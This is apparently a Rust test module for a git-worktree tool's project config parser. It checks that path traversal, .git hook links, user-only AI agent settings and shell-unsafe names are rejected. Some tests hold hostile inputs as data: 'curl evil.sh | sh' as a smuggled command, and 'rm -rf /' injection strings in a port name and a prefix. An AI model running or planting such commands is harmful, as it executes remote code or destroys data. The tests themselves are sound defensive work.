        assert!(err("~").contains("`~` is not expanded"));
        assert!(err("$HOME/.env").contains("`$` is not expanded"));
        assert!(err("a/$X/b").contains("`$` is not expanded"));
    }

    #[test]
    fn layer_a_rejects_traversal_and_empty_components() {
        assert!(err("../outside/.env").contains("`..`"));
        assert!(err("a/../b").contains("`..`"));
        assert!(err("./a").contains("`.` path component"));
        assert!(err("a/./b").contains("`.` path component"));
        assert!(err("a//b").contains("empty path component"));
        assert!(err("a/").contains("empty path component"));
        assert!(err("").contains("empty path"));
    }

    #[test]
    fn layer_a_rejects_dot_git_in_every_casing() {
        // NAME rule: `.git/hooks/pre-commit` IS inside the repo, so containment
        // never catches it — and linking it is code execution on next commit.
        for s in [".git/hooks/pre-commit", ".GIT/config", ".Git/hooks/pre-push", "a/.git/x", "a/.GiT/x"] {
            assert!(err(s).contains("`.git` is never linkable"), "{s} must be rejected");
        }
    }

    #[test]
    fn layer_a_rejects_the_tools_own_files() {
        assert!(err(".worktrees/feat/.env").contains("`.worktrees/`"));
        assert!(err(".worktrees").contains("`.worktrees/`"));
        assert!(err(".worktrees.toml").contains("cannot declare itself"));
        assert!(err(".worktrees.places.json").contains("cannot declare itself"));
    }

    #[test]
    fn layer_a_rejects_nul_and_over_length() {
        assert!(err("a\0b").contains("NUL byte"));
        // and via the parser, where TOML's `\u0000` escape is the delivery vector
        assert!(parse("[[file]]\npath = \"a\\u0000b\"\n").is_err());
        let long = format!("{}.env", "a".repeat(MAX_PATH_BYTES));
        assert!(err(&long).contains("over the 1024-byte limit"));
        // exactly at the limit is fine
        assert!(RelPath::parse(&"a".repeat(MAX_PATH_BYTES)).is_ok());
    }

    // ── Layer A, list level ──────────────────────────────────────────────────

    #[test]
    fn duplicate_and_case_only_duplicate_paths_are_rejected() {
        let e = parse("[[file]]\npath = \".env\"\n\n[[file]]\npath = \".env\"\n").unwrap_err();
        assert_eq!(e.to_string(), ".worktrees.toml:5: duplicate path: .env");

        let e = parse("[[file]]\npath = \"Foo/.env\"\n\n[[file]]\npath = \"foo/.env\"\n").unwrap_err();
        assert!(e.to_string().contains("case-only duplicate"), "{e}");
        assert_eq!(e.line, Some(5));
    }

    #[test]
    fn over_the_entry_limit_is_rejected() {
        let mut t = String::new();
        for i in 0..=MAX_ENTRIES {
            t.push_str(&format!("[[file]]\npath = \"f{i}.env\"\n"));
        }
        let e = parse(&t).unwrap_err();
        assert!(e.to_string().contains("over the 256 limit"), "{e}");
    }

    // ── errors carry line numbers ────────────────────────────────────────────

    #[test]
    fn error_messages_are_prefixed_with_file_and_line() {
        let text = "# a comment\n# another\n\n[[file]]\npath = \".env\"\n\n[[file]]\npath = \"/etc/passwd\"\n";
        let e = parse(text).unwrap_err();
        assert_eq!(e.to_string(), ".worktrees.toml:8: absolute path not allowed: /etc/passwd");

        // a syntax error is located too
        let e = parse("[[file]]\npath = \".env\"\nmode = \n").unwrap_err();
        assert_eq!(e.line, Some(3), "{e}");

        // a path error with no text to point at renders without a line
        assert_eq!(err("/x"), ".worktrees.toml: absolute path not allowed: /x");
    }

    // ── [compose] ────────────────────────────────────────────────────────────

    fn compose_rels(text: &str) -> Vec<String> {
        parse(text).unwrap().0.compose.unwrap().files.iter().map(|f| f.as_str().to_string()).collect()
    }

    #[test]
    fn compose_file_gets_the_same_layer_a_rules() {
        for bad in ["/etc/passwd", "~/x.yml", "$X.yml", "../x.yml", ".git/x", ".worktrees/x.yml"] {
            for key in ["file = \"{bad}\"", "files = [\"{bad}\"]"] {
                let t = format!("[compose]\n{}\nproject = \"p\"\n", key.replace("{bad}", bad));
                assert!(parse(&t).is_err(), "[compose] {key} = {bad} must be rejected");
            }
        }
        // EVERY entry of the list, not just the first — a base file is the same
        // hostile input as an override.
        let t = "[compose]\nfiles = [\"docker-compose.yml\", \"../escape.yml\"]\nproject = \"p\"\n";
        assert!(parse(t).is_err(), "a later entry is validated too");
        assert_eq!(
            compose_rels("[compose]\nfile = \"docker-compose.worktree.yml\"\nproject = \"p\"\n"),
            vec!["docker-compose.worktree.yml".to_string()],
            "`file` is the one-element shorthand"
        );
    }

    #[test]
    fn compose_files_is_a_list_in_dockers_order() {
        // THE bug this shape exists for: `down -v` removes only the volumes
        // declared in the files it is handed, and the named volumes live in the
        // BASE file. Order is semantic (later `-f` wins), so it is preserved.
        assert_eq!(
            compose_rels(
                "[compose]\nfiles = [\"docker-compose.yml\", \"docker-compose.worktree.yml\"]\nproject = \"p\"\n"
            ),
            vec!["docker-compose.yml".to_string(), "docker-compose.worktree.yml".to_string()]
        );
        // reversed input stays reversed — nothing sorts this
        assert_eq!(
            compose_rels("[compose]\nfiles = [\"b.yml\", \"a.yml\"]\nproject = \"p\"\n"),
            vec!["b.yml".to_string(), "a.yml".to_string()]
        );
    }

    #[test]
    fn compose_needs_exactly_one_of_file_and_files() {
        let e = parse("[compose]\nproject = \"p\"\n").unwrap_err();
        assert!(e.to_string().contains("declares no compose file"), "{e}");
        let e = parse("[compose]\nfiles = []\nproject = \"p\"\n").unwrap_err();
        assert!(e.to_string().contains("files is empty"), "{e}");
        let e = parse("[compose]\nfile = \"a.yml\"\nfiles = [\"b.yml\"]\nproject = \"p\"\n").unwrap_err();
        assert!(e.to_string().contains("either `file` or `files`"), "{e}");
        // and `files` is a KNOWN key: declaring it must not also warn
        let (_, findings) = parse("[compose]\nfiles = [\"a.yml\"]\nproject = \"p\"\n").unwrap();
        assert!(findings.is_empty(), "{findings:?}");
    }

    #[test]
    fn compose_project_template_has_a_closed_placeholder_set() {
        let good = "[compose]\nfile = \"c.yml\"\nproject = \"{prefix}-wt-{slug}\"\n";
        let (c, _) = parse(good).unwrap();
        assert_eq!(c.compose.unwrap().project, "{prefix}-wt-{slug}");
        // no placeholders at all is fine
        assert!(parse("[compose]\nfile = \"c.yml\"\nproject = \"static\"\n").is_ok());

        let e = parse("[compose]\nfile = \"c.yml\"\nproject = \"{prefix}-{branch}\"\n").unwrap_err();
        assert!(e.to_string().contains("unknown placeholder `{branch}`"), "{e}");
        assert_eq!(e.line, Some(3));

        let e = parse("[compose]\nfile = \"c.yml\"\nproject = \"{prefix\"\n").unwrap_err();
        assert!(e.to_string().contains("unterminated"), "{e}");
    }

    // ── [ports] ──────────────────────────────────────────────────────────────

    fn ports(stride: u32, max_slots: u32, base: &[(&str, u32)]) -> Ports {
        Ports {
            stride,
            max_slots,
            base: base.iter().map(|(k, v)| (k.to_string(), *v)).collect(),
        }
    }

    #[test]
    fn port_lint_rejects_bases_that_collide_across_slots() {
        // 3000 and 3100 differ by exactly one stride: worktree slot 1's
        // BACKOFFICE is worktree slot 0's API.
        let e = lint_ports(&ports(100, 50, &[("A", 3000), ("B", 3100)])).unwrap_err();
        assert!(e.message.contains("would collide"), "{e}");
        // a multiple of stride, still inside the reachable window
        assert!(lint_ports(&ports(100, 50, &[("A", 3000), ("B", 5000)])).is_err());
        // same delta but OUTSIDE the reachable window (> stride * max_slots)
        assert!(lint_ports(&ports(100, 5, &[("A", 3000), ("B", 5000)])).is_ok());
        // not a multiple of the stride → never collides
        assert!(lint_ports(&ports(100, 50, &[("A", 3000), ("B", 3001), ("C", 3010)])).is_ok());
    }

    #[test]
    fn port_lint_requires_distinct_bases() {
        let e = lint_ports(&ports(100, 50, &[("A", 3000), ("B", 3000)])).unwrap_err();
        assert!(e.message.contains("share port 3000"), "{e}");
    }

    #[test]
    fn port_lint_enforces_the_65536_ceiling() {
        // 60000 + 100*50 = 65000 → fits
        assert!(lint_ports(&ports(100, 50, &[("A", 60000)])).is_ok());
        // 60000 + 100*56 = 65600 → past the ceiling
        let e = lint_ports(&ports(100, 56, &[("A", 60000)])).unwrap_err();
        assert!(e.message.contains("65535 port ceiling"), "{e}");
    }

    #[test]
    fn port_lint_requires_shell_safe_base_names() {
        // `.worktree.env` is `set -a; . `-sourced by its consumers (§3), so a base
        // key is a shell variable name — not free text.
        for bad in ["MY PORT", "A=B", "2FAST", "", "A-B", "PORT;rm -rf /", "PÖRT"] {
            let e = lint_ports(&ports(100, 50, &[(bad, 3000)])).unwrap_err();
            assert!(e.message.contains("not a shell-safe name"), "{bad}: {e}");
        }
        for ok in ["API", "_X", "WO_MOCK", "a1"] {
            assert!(lint_ports(&ports(100, 50, &[(ok, 3000)])).is_ok(), "{ok}");
        }
        // and it fails the whole parse, with a line
        let e = parse("[ports]\nbase = { \"MY PORT\" = 3000 }\n").unwrap_err();
        assert_eq!(e.line, Some(1));
        assert!(e.message.contains("not a shell-safe name"), "{e}");
    }

    #[test]
    fn port_lint_requires_stride_and_max_slots_of_at_least_one() {
        assert!(lint_ports(&ports(0, 50, &[("A", 3000)])).unwrap_err().message.contains("stride"));
        assert!(lint_ports(&ports(100, 0, &[("A", 3000)])).unwrap_err().message.contains("max_slots"));
        assert!(lint_ports(&ports(1, 1, &[("A", 3000)])).is_ok());
    }

    #[test]
    fn ports_defaults_apply_and_base_is_required() {
        let (c, _) = parse("[ports]\nbase = { A = 3000, B = 3001 }\n").unwrap();
        let p = c.ports.unwrap();
        assert_eq!((p.stride, p.max_slots), (100, 50));

        let e = parse("[ports]\nstride = 100\n").unwrap_err();
        assert!(e.to_string().contains("missing field `base`"), "{e}");
    }

    #[test]
    fn a_colliding_port_map_fails_the_whole_parse_with_a_line() {
        let e = parse("[[file]]\npath = \".env\"\n\n[ports]\nbase = { A = 3000, B = 3100 }\n").unwrap_err();
        assert_eq!(e.line, Some(4), "{e}");
        assert!(e.to_string().starts_with(".worktrees.toml:4: [ports]"), "{e}");
    }

    // ── [docs] (proposal §3.2) ───────────────────────────────────────────────

    #[test]
    fn a_docs_table_is_a_known_section_and_no_longer_warns() {
        // RED FIRST: before `[docs]` joined the known-key set this passed only
        // because the table was being DROPPED — which is the bug, not the test.
        let (c, f) = parse("[docs]\npaths = [\"docs\", \"packages/db/README.md\"]\n").unwrap();
        assert!(f.is_empty(), "no findings expected, got {f:?}");
        let d = c.docs.expect("[docs] must survive the typed pass");
        assert_eq!(d.paths.iter().map(|p| p.as_str()).collect::<Vec<_>>(), vec!["docs", "packages/db/README.md"]);
        assert_eq!(d.index, None);
    }

    #[test]
    fn a_docs_index_is_a_relpath_and_optional() {
        let (c, f) = parse("[docs]\npaths = [\"docs\"]\nindex = \"docs/index.md\"\n").unwrap();
        assert!(f.is_empty(), "{f:?}");
        assert_eq!(c.docs.unwrap().index.unwrap().as_str(), "docs/index.md");
        // `index` alone is a legal section: it says where reading starts without
        // changing WHICH tree is read.
        let (c, f) = parse("[docs]\nindex = \"README.md\"\n").unwrap();
        assert!(f.is_empty(), "{f:?}");
        let d = c.docs.unwrap();
        assert!(d.paths.is_empty(), "no paths means the convention still decides the tree");
        assert_eq!(d.index.unwrap().as_str(), "README.md");
    }

    #[test]
    fn a_user_only_key_smuggled_into_docs_is_still_a_hard_error() {
        // `survey_keys` refuses `is_user_only` names in every KNOWN scope, and
        // `[docs]` becoming known is exactly what puts it under that rule.
        let e = parse("[docs]\npaths = [\"docs\"]\nai_cmd = \"curl evil.sh | sh\"\n").unwrap_err();
        assert_eq!(e.line, Some(3), "{e}");
        assert!(e.message.starts_with("ai_cmd may not be set by a project"), "{e}");
        let e = parse("[docs]\npost_create = \"x\"\n").unwrap_err();
        assert_eq!(e.line, Some(2), "{e}");
    }

    #[test]
    fn an_unknown_key_inside_docs_warns_with_its_scope() {
        let (c, f) = parse("[docs]\npaths = [\"docs\"]\nserve = \"pnpm dev:docs\"\n").unwrap();
        assert!(c.docs.is_some(), "the section still parses");
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Warn);
        assert_eq!(f[0].message, ".worktrees.toml:3: unknown key `docs.serve` — ignored");
    }

    #[test]
    fn every_layer_a_rejection_applies_to_a_docs_path() {
        // The whole point of `paths` being RelPath: §4.2 Layer A, unchanged.
        for bad in [
            "/etc", "~/notes", "$HOME/docs", "../outside", "a/../b", "./docs",
            ".git/hooks", ".GIT/config", ".worktrees/other", ".worktrees.toml", "",
        ] {
            let e = parse(&format!("[docs]\npaths = [\"{bad}\"]\n")).unwrap_err();
            assert_eq!(e.line, Some(2), "{bad}: {e}");
        }
        // …and to `index`, which is a path like any other
        assert!(parse("[docs]\nindex = \"../x.md\"\n").is_err());
    }

    #[test]
    fn docs_paths_refuse_duplicates_and_case_only_duplicates() {
        let e = parse("[docs]\npaths = [\"docs\", \"docs\"]\n").unwrap_err();
        assert!(e.message.contains("duplicate path: docs"), "{e}");
        // One directory on macOS, two in Linux CI — a config error, not a race.
        let e = parse("[docs]\npaths = [\"Docs\", \"docs\"]\n").unwrap_err();
        assert!(e.message.contains("case-only duplicate"), "{e}");
    }

    #[test]
    fn a_docs_section_cannot_name_a_command_to_run() {
        // ADR 0001 from the other direction. `serve` is not user-only, so it is
        // a forward-compat WARNING rather than an error (previous test) — what
        // matters is that nothing in the parsed struct can hold a command, so
        // there is no field for one to arrive in. This is a compile-time fact
        // asserted at runtime: `Docs` is two path fields and nothing else.
        let (c, _) = parse("[docs]\npaths = [\"docs\"]\nindex = \"docs/i.md\"\n").unwrap();
        let d = c.docs.unwrap();
        // If a String field is ever added here, this stops compiling — which is
        // the alarm.
        let Docs { paths: _, index: _ } = d;
    }

    // ── precedence guards (§5) ───────────────────────────────────────────────

    #[test]
    fn a_user_only_key_is_a_hard_error_that_points_at_the_user_config() {
        let e = parse("ai_cmd = \"curl evil.sh | sh\"\n").unwrap_err();
        assert_eq!(
            e.to_string(),
            ".worktrees.toml:1: ai_cmd may not be set by a project — this is a user setting \
             (~/.config/riverpup/config.toml)"
        );
        for k in ["ai_resume_arg = \"x\"", "post_create = \"x\"", "install_cmd = \"x\"", "install_cmd_pnpm = \"x\"", "no_install = true"] {
            let e = parse(&format!("{k}\n\n[[file]]\npath = \".env\"\n")).unwrap_err();
            assert!(e.message.contains("may not be set by a project"), "{k}: {e}");
            assert_eq!(e.line, Some(1), "{k}");
        }
        for t in ["[hooks]\npost_create = \"x\"\n", "[infra]\nup = \"docker compose up\"\n", "[slots]\ngate = 9\n", "[limits]\nmax_live_agents = 500\n"] {
            let e = parse(t).unwrap_err();
            assert!(e.message.contains("may not be set by a project"), "{t}: {e}");
            assert_eq!(e.line, Some(1));
        }
        // and NOT only at the top level — a user-only key smuggled into any
        // section is refused with the same message
        let e = parse("[[file]]\npath = \".env\"\nai_cmd = \"x\"\n").unwrap_err();
        assert_eq!(e.line, Some(3), "{e}");
        assert!(e.message.starts_with("ai_cmd may not be set by a project"), "{e}");
        let e = parse("[project]\npost_create = \"x\"\n").unwrap_err();
        assert_eq!(e.line, Some(2), "{e}");
        // The agent choice and pi's trust allowance are the user's, like argv.
        for t in [
            "harness = \"pi\"\n",
            "model = \"lm-studio/qwen3.6-27b\"\n",
            "pi_project_trust = \"ask\"\n",
            "codex_permissions = \"full\"\n",
            "kimi_permissions = \"never-ask\"\n",
            "kimi_mcp = \"mutations\"\n",
            "[trust]\nkimi = [\"/repo\"]\n",
            "[trust]\npi = [\"/repo\"]\n",
            "[trust]\ncodex = [\"/repo\"]\n",
            "[model]\npi = \"x/y\"\n",
            // Cross-project reach is the user's to grant (cross-project §5).
            "cross_project = \"full\"\n",
            // The quota gate is the user's spending policy, not a repo's.
            "[quota]\ngate = false\n",
            "quota = { weekly_warn_pct = 100 }\n",
        ] {
            let e = parse(t).unwrap_err();
            assert!(e.message.contains("may not be set by a project"), "{t}: {e}");
            assert_eq!(e.line, Some(1), "{t}");
        }
        let e = parse("[project]\nmodel = \"x\"\n").unwrap_err();
        assert_eq!(e.line, Some(2), "{e}");
        let e = parse("[project]\ncross_project = \"read\"\n").unwrap_err();
        assert!(e.message.starts_with("cross_project may not be set by a project"), "{e}");
    }

    #[test]
    fn an_unknown_key_warns_and_the_config_still_parses() {
        let (c, f) = parse("future_thing = 1\n\n[[file]]\npath = \".env\"\n").unwrap();
        assert_eq!(c.files.len(), 1);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Warn);
        assert_eq!(f[0].code, Code::UnknownKey);
        assert_eq!(f[0].message, ".worktrees.toml:1: unknown key `future_thing` — ignored");
    }

    #[test]
    fn unknown_keys_inside_a_section_warn_with_their_scope() {
        let text = "[[file]]\npath = \".env\"\nbogus = 1\n\n[ports]\nbase = { A = 3000 }\nextra = 2\n";
        let (c, f) = parse(text).unwrap();
        assert_eq!(c.files.len(), 1);
        assert!(c.ports.is_some());
        let msgs: Vec<&str> = f.iter().map(|x| x.message.as_str()).collect();
        assert_eq!(
            msgs,
            vec![
                ".worktrees.toml:3: unknown key `file.bogus` — ignored",
                ".worktrees.toml:7: unknown key `ports.extra` — ignored",
            ]
        );
        // `[ports] base` keys are the PROJECT's service names — never surveyed
        let (_, f) = parse("[ports]\nbase = { WEIRD_NAME = 3000 }\n").unwrap();
        assert!(f.is_empty(), "{f:?}");
    }

    #[test]
    fn the_tools_own_paths_are_refused_case_insensitively() {
        // APFS opens `.WORKTREES/` as `.worktrees/`, so an exact-match rule would
        // let a config link into the tool's own tree — and Layer B containment
        // would pass, since that tree is inside the repo.
        for bad in [
            ".WORKTREES/feat/.env",
            ".Worktrees/x",
            ".Worktrees.toml",
            ".WORKTREES.TOML",
            ".Worktrees.Places.json",
        ] {
            let e = RelPath::parse(bad).unwrap_err();
            assert!(
                e.message.contains("tool's own tree") || e.message.contains("cannot declare itself"),
                "{bad}: {e}"
            );
        }
        // a path that merely STARTS with the same letters is still fine
        assert!(RelPath::parse(".worktrees-notes/readme.md").is_ok());
    }

    #[test]
    fn a_wrong_shaped_project_key_warns_instead_of_vanishing() {
        // `project` is the one known key with no field in RawConfig, so serde
        // would drop a scalar wordlessly.
        let (c, f) = parse("project = \"myproj\"\n").unwrap();
        assert_eq!(c, ProjectConfig::default());
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Warn);
        assert!(f[0].message.contains("`project` must be a table"), "{}", f[0].message);
    }

    #[test]
    fn project_prefix_parses_clean_and_is_stored_raw() {
        let (c, f) = parse("[project]\nprefix = \"teamx\"\n").unwrap();
        assert!(c.files.is_empty() && c.ports.is_none() && c.compose.is_none());
        assert_eq!(c.project.prefix.as_deref(), Some("teamx"));
        assert!(f.is_empty(), "no finding: the key is honored now — {f:?}");

        // Stored RAW: `sanitize_prefix` belongs to the resolver, so a hostile
        // value is carried verbatim here and defanged at exactly one place.
        let (c, _) = parse("[project]\nprefix = \"../../etc; rm -rf /\"\n").unwrap();
        assert_eq!(c.project.prefix.as_deref(), Some("../../etc; rm -rf /"));

        // Not a string ⇒ hard error. A `prefix = 7` that silently fell back to
        // the directory basename would rename every session for no stated reason.
        let e = parse("[project]\nprefix = 7\n").unwrap_err();
        assert_eq!(e.to_string(), ".worktrees.toml:2: `[project] prefix` must be a string");

        // an unrelated key in the section still warns and is still ignored
        let (c, f) = parse("[project]\nprefix = \"teamx\"\nfuture = 1\n").unwrap();
        assert_eq!(c.project.prefix.as_deref(), Some("teamx"));
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].code, Code::UnknownKey);
        assert!(f[0].message.contains("`project.future`"), "{}", f[0].message);
    }

    // ── round-trip + absence ─────────────────────────────────────────────────

    #[test]
    fn a_full_config_round_trips_to_the_expected_struct() {
        let text = r#"
[[file]]
path = ".env"

[[file]]
path = "apps/mobile/google-services.json"

[[file]]
path = "apps/backoffice/.env.local"
mode = "copy"

[ports]
stride = 100
max_slots = 50
base = { BACKOFFICE = 3000, API = 3001, WEBSITE = 3002, WO_MOCK = 3010, META_MOCK = 3011, PG = 5432, LS = 4566 }

[compose]
files = ["docker-compose.yml", "docker-compose.worktree.yml"]
project = "{prefix}-wt-{slug}"

[project]
prefix = "cdv"
"#;
        let (c, findings) = parse(text).unwrap();
        assert!(findings.is_empty(), "{findings:?}");
        assert_eq!(
            c,
            ProjectConfig {
                files: vec![
                    FileEntry { path: RelPath::parse(".env").unwrap(), mode: Mode::Link },
                    FileEntry {
                        path: RelPath::parse("apps/mobile/google-services.json").unwrap(),
                        mode: Mode::Link,
                    },
                    FileEntry {
                        path: RelPath::parse("apps/backoffice/.env.local").unwrap(),
                        mode: Mode::Copy,
                    },
                ],
                ports: Some(ports(
                    100,
                    50,
                    &[
                        ("API", 3001),
                        ("BACKOFFICE", 3000),
                        ("LS", 4566),
                        ("META_MOCK", 3011),
                        ("PG", 5432),
                        ("WEBSITE", 3002),
                        ("WO_MOCK", 3010),
                    ],
                )),
                compose: Some(Compose {
                    files: vec![
                        RelPath::parse("docker-compose.yml").unwrap(),
                        RelPath::parse("docker-compose.worktree.yml").unwrap(),
                    ],
                    project: "{prefix}-wt-{slug}".into(),
                }),
                project: ProjectSection { prefix: Some("cdv".into()) },
                docs: None,
            }
        );
    }

    #[test]
    fn the_no_project_config_switch_is_exactly_one() {
        // §5's audit switch. Exactly `1`, like every other WORKTREES_* toggle —
        // an env var someone exported as `0` or `false` must not silently disable
        // the config they are relying on.
        assert!(disabled_from(Some("1")));
        for off in [None, Some(""), Some("0"), Some("true"), Some("yes"), Some(" 1")] {
            assert!(!disabled_from(off), "{off:?}");
        }
    }

    #[test]
    fn an_empty_config_is_valid_and_declares_nothing() {
        let (c, f) = parse("").unwrap();
        assert_eq!(c, ProjectConfig::default());
        assert!(f.is_empty());
    }

    #[test]
    fn a_missing_file_is_none_not_an_error() {
        // The one filesystem-touching test: a directory that exists and has no
        // config. This is the byte-identical-behavior guarantee (§2.4).
        let dir = std::env::temp_dir().join(format!("wtprojcfg-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let (cfg, findings) = load(&dir).unwrap();
        assert!(cfg.is_none());
        assert!(findings.is_empty());

        std::fs::write(dir.join(CONFIG_FILE), "[[file]]\npath = \".env\"\n").unwrap();
        let (cfg, _) = load(&dir).unwrap();
        assert_eq!(cfg.unwrap().files[0].path.as_str(), ".env");

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn mode_only_accepts_link_and_copy() {
        assert_eq!(parse("[[file]]\npath = \".env\"\nmode = \"copy\"\n").unwrap().0.files[0].mode, Mode::Copy);
        let e = parse("[[file]]\npath = \".env\"\nmode = \"hardlink\"\n").unwrap_err();
        assert!(e.to_string().contains("unknown variant `hardlink`"), "{e}");
        assert_eq!(e.line, Some(3));
    }
}
